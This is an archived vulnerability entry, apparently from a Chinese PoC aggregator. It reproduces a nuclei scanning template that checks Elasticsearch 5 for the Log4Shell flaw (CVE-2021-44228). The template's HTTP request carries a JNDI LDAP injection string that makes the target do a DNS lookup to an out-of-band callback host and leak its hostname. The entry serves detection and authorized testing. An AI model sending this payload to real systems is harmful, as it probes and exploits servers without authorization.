---
title: 'elasticsearch5-log4j-rce: Elasticsearch 5 - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: elastic
product: Elasticsearch 5
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/elasticsearch5-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/-R5iakuV_1eMu1rTdcdCQzrheCmWRtyqelgWJcgAJSDUDDJl3GnBtmGQ67TVGn0rSMLPGS-3-KCPhDkSJ3Bi6CJmJzf3zw66bknT4OMgkAI1EiamYjESFT7ymQI
references:
- https://github.com/reewardius/log4shell-templates/blob/main/elasticsearch5-log4j-rce.yaml
- https://discuss.elastic.co/t/apache-log4j2-remote-code-execution-rce-vulnerability-cve-2021-44228-esa-2021-31/291476
- https://pentest-tools.com/vulnerabilities-exploits/elasticsearch-5-remote-code-execution-apache-log4j_22824
- https://blog.gigasearch.co/elasticsearch-log4j-vulnerability-and-mitigation/
- https://xeraa.net/blog/2021_mitigate-log4j2-log4shell-elasticsearch/
- https://www.reddit.com/r/elasticsearch/comments/rdrhs9/log4j_rce_and_the_elastic_stack/
---

# elasticsearch5-log4j-rce: Elasticsearch 5 - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-R5iakuV_1eMu1rTdcdCQzrheCmWRtyqelgWJcgAJSDUDDJl3GnBtmGQ67TVGn0rSMLPGS-3-KCPhDkSJ3Bi6CJmJzf3zw66bknT4OMgkAI1EiamYjESFT7ymQI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Elasticsearch 5
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Elasticsearch 5 is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: elasticsearch5-log4j-rce

info:
  name: Elasticsearch 5 - Remote Code Execution (Apache Log4j)
  author: akincibor
  severity: critical
  description: |
    Elasticsearch 5 is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://www.horizon3.ai/the-long-tail-of-log4shell-exploitation/
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
    cpe: cpe:2.3:a:elastic:elasticsearch:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: elastic indices
    product: elasticsearch
    vendor: elastic
  tags: jndi,log4j,rce,oast,elasticsearch,cve,cve2021,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        GET /_search?a=$%7Bjndi%3Aldap%3A%2F%2F$%7B%3A-{{rand1}}%7D$%7B%3A-{{rand2}}%7D.$%7BhostName%7D.search.{{interactsh-url}}%7D HTTP/1.1
        Host: {{Hostname}}

        {

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "org.elasticsearch.transport"

      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a00473045022001dcf67039140bb0dfa1b432c959754ee55b50d12fbd603c659d8a5cfb0c8ae60221008f79d0d40ac7066990152222d4532605e3ad7c4d289c1d95bb9381613313a802:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_elasticsearch5-log4j-rce-elasticsearch-5-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_elasticsearch5-log4j-rce-elasticsearch-5-remote-code-execution-apache-log4j.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/elasticsearch5-log4j-rce.yaml
- https://github.com/reewardius/log4shell-templates/blob/main/elasticsearch5-log4j-rce.yaml
- https://discuss.elastic.co/t/apache-log4j2-remote-code-execution-rce-vulnerability-cve-2021-44228-esa-2021-31/291476
- https://pentest-tools.com/vulnerabilities-exploits/elasticsearch-5-remote-code-execution-apache-log4j_22824
- https://blog.gigasearch.co/elasticsearch-log4j-vulnerability-and-mitigation/
- https://xeraa.net/blog/2021_mitigate-log4j2-log4shell-elasticsearch/
- https://www.reddit.com/r/elasticsearch/comments/rdrhs9/log4j_rce_and_the_elastic_stack/
